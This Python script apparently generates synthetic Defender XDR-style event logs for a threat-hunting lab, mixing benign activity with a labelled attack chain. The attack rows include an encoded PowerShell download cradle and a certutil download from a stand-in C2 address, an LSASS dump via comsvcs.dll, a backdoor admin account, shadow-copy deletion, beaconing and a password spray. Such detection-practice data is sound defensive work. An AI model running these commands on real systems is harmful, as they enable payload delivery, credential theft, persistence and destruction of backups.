"""Generate the synthetic Defender XDR style tables used by the hunts and tests.

Everything here is invented lab data: RFC 5737 / private IP ranges, a fictional CORP domain,
fixed random seed. The attack chain mirrors the WS-FIN-07 scenario used across this portfolio.

    python scripts/generate_dataset.py      # rewrites data/*.jsonl
"""
from __future__ import annotations

import base64
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

SEED = 20261203
START = datetime(2026, 12, 3, 0, 0, tzinfo=timezone.utc)
END = datetime(2026, 12, 5, 0, 0, tzinfo=timezone.utc)
OUT = Path(__file__).resolve().parents[1] / "data"

C2 = "198.51.100.200"
SPRAY_IP = "203.0.113.45"
VICTIM = "WS-FIN-07.corp.local"

WORKSTATIONS = [f"WS-FIN-{i:02d}.corp.local" for i in range(1, 8)] + [f"WS-HR-{i:02d}.corp.local" for i in range(1, 4)]
USERS = {h: u for h, u in zip(WORKSTATIONS, ["j.kraus", "m.becker", "s.wolf", "t.neumann", "l.fischer", "k.braun",
                                             "a.weber", "n.schulz", "p.koch", "e.richter"])}
SERVERS = ["SRV-UPD-01.corp.local", "DC-01.corp.local"]


def enc(ps: str) -> str:
    return base64.b64encode(ps.encode("utf-16-le")).decode()


def ts(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")


def main(out: Path = OUT) -> None:
    rnd = random.Random(SEED)
    proc, net, logon = [], [], []

    def p(t, host, user, parent, image, cmd, label="benign"):
        proc.append({"Timestamp": ts(t), "DeviceName": host, "AccountDomain": "CORP", "AccountName": user,
                     "InitiatingProcessFileName": parent, "FileName": image, "ProcessCommandLine": cmd,
                     "Label": label})

    def n(t, host, parent, ip, port, url="", label="benign"):
        net.append({"Timestamp": ts(t), "DeviceName": host, "InitiatingProcessFileName": parent,
                    "ActionType": "ConnectionSuccess", "RemoteIP": ip, "RemotePort": port, "RemoteUrl": url,
                    "Label": label})

    def lg(t, host, user, action, ip, ltype="Network", label="benign"):
        logon.append({"Timestamp": ts(t), "DeviceName": host, "AccountDomain": "CORP", "AccountName": user,
                      "ActionType": action, "LogonType": ltype, "RemoteIP": ip, "Label": label})

    # ---------------- benign background, two working days
    for day in range(2):
        base = START + timedelta(days=day)
        for host in WORKSTATIONS:
            user = USERS[host]
            t = base + timedelta(hours=7, minutes=rnd.randint(30, 59))
            lg(t, host, user, "LogonSuccess", "", "Interactive")
            if rnd.random() < 0.3:  # an honest typo before the right password
                lg(t - timedelta(seconds=20), host, user, "LogonFailed", "", "Interactive")
            for app, cmd in [("chrome.exe", '"chrome.exe" --profile-directory=Default'),
                             ("OUTLOOK.EXE", '"OUTLOOK.EXE"'), ("WINWORD.EXE", '"WINWORD.EXE" /n "Q4-report.docx"'),
                             ("EXCEL.EXE", '"EXCEL.EXE" "budget-2027.xlsx"'), ("Teams.exe", '"Teams.exe"')]:
                p(t + timedelta(minutes=rnd.randint(1, 240)), host, user, "explorer.exe", app, cmd)
            # SCCM compliance check: encoded PowerShell, benign (look-alike for hunt 01)
            p(base + timedelta(hours=10, minutes=rnd.randint(0, 59)), host, "SYSTEM", "CcmExec.exe", "powershell.exe",
              "powershell.exe -NoLogo -NonInteractive -enc " + enc("Get-HotFix"))
            # Defender signature updates: regular, benign (look-alike for hunt 07)
            for h in range(24):
                n(base + timedelta(hours=h, minutes=5, seconds=rnd.randint(0, 50)), host, "MsMpEng.exe",
                  "192.0.2.10", 443, "definitionupdates.example.net")
            # browsing: irregular
            for _ in range(rnd.randint(25, 40)):
                n(base + timedelta(hours=rnd.randint(8, 17), minutes=rnd.randint(0, 59), seconds=rnd.randint(0, 59)),
                  host, "chrome.exe", f"192.0.2.{rnd.randint(20, 250)}", 443)
        # IT admin activity that looks suspicious but is not
        adm_t = base + timedelta(hours=13, minutes=12)
        p(adm_t, "WS-HR-02.corp.local", "it.admin", "cmd.exe", "net.exe",
          'net.exe localgroup "Remote Desktop Users" CORP\\p.koch /add')
        p(adm_t + timedelta(minutes=3), "SRV-UPD-01.corp.local", "svc_backup", "BackupAgent.exe", "vssadmin.exe",
          "vssadmin.exe list shadows")
        p(adm_t + timedelta(minutes=9), "SRV-UPD-01.corp.local", "it.admin", "powershell.exe", "certutil.exe",
          "certutil.exe -hashfile C:\\Packages\\agent.msi SHA256")
        p(adm_t + timedelta(minutes=14), "SRV-UPD-01.corp.local", "it.admin", "explorer.exe", "powershell.exe",
          "powershell.exe -File C:\\Scripts\\Get-DiskReport.ps1")
        # a few service-account logons on the DC
        for k in range(30):
            lg(base + timedelta(hours=rnd.randint(6, 19), minutes=rnd.randint(0, 59)), "DC-01.corp.local",
               rnd.choice(list(USERS.values())), "LogonSuccess", f"10.0.1.{rnd.randint(10, 40)}")

    # ---------------- attack chain on WS-FIN-07 (3 Dec), all labelled "attack"
    t0 = datetime(2026, 12, 3, 9, 14, 6, tzinfo=timezone.utc)
    user = "a.weber"
    cradle = f"$c=New-Object Net.WebClient;$c.DownloadFile('http://{C2}/u.exe','C:\\Users\\Public\\u.exe')"
    p(t0, VICTIM, user, "WINWORD.EXE", "powershell.exe", "powershell.exe -nop -w hidden -enc " + enc(cradle), "attack")
    p(t0 + timedelta(minutes=2), VICTIM, user, "powershell.exe", "certutil.exe",
      f"certutil.exe -urlcache -split -f http://{C2}/tools.zip C:\\Users\\Public\\t.zip", "attack")
    p(t0 + timedelta(minutes=4), VICTIM, user, "powershell.exe", "u.exe", "C:\\Users\\Public\\u.exe", "attack")
    p(t0 + timedelta(minutes=8), VICTIM, user, "u.exe", "rundll32.exe",
      "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 664 C:\\Users\\Public\\l.dmp full", "attack")
    p(t0 + timedelta(minutes=10), VICTIM, user, "u.exe", "net.exe",
      "net.exe user svc_backup2 Winter2026! /add", "attack")
    p(t0 + timedelta(minutes=11), VICTIM, user, "u.exe", "net.exe",
      "net.exe localgroup administrators svc_backup2 /add", "attack")
    p(t0 + timedelta(minutes=26), VICTIM, user, "u.exe", "vssadmin.exe", "vssadmin.exe delete shadows /all /quiet",
      "attack")
    # C2 beacon: every ~300 s with jitter, from 09:20 on 3 Dec until the end of the data
    t = t0 + timedelta(minutes=6)
    while t < END:
        n(t, VICTIM, "u.exe", C2, 443, "", "attack")
        t += timedelta(seconds=300 + rnd.randint(-25, 25))

    # ---------------- password spray against the DC (4 Dec, 02:10)
    targets = sorted(USERS.values()) + ["it.admin", "svc_backup", "administrator", "helpdesk", "hr.shared"]
    st = datetime(2026, 12, 4, 2, 10, tzinfo=timezone.utc)
    for k, acc in enumerate(targets):
        lg(st + timedelta(seconds=7 * k), "DC-01.corp.local", acc, "LogonFailed", SPRAY_IP, "Network", "attack")

    out.mkdir(parents=True, exist_ok=True)
    for name, rows in [("DeviceProcessEvents", proc), ("DeviceNetworkEvents", net), ("DeviceLogonEvents", logon)]:
        rows.sort(key=lambda r: r["Timestamp"])
        with (out / f"{name}.jsonl").open("w", encoding="utf-8", newline="\n") as fh:
            for r in rows:
                fh.write(json.dumps(r, ensure_ascii=False) + "\n")
        print(f"{name}: {len(rows)} rows ({sum(r['Label'] == 'attack' for r in rows)} attack)")


if __name__ == "__main__":
    main()
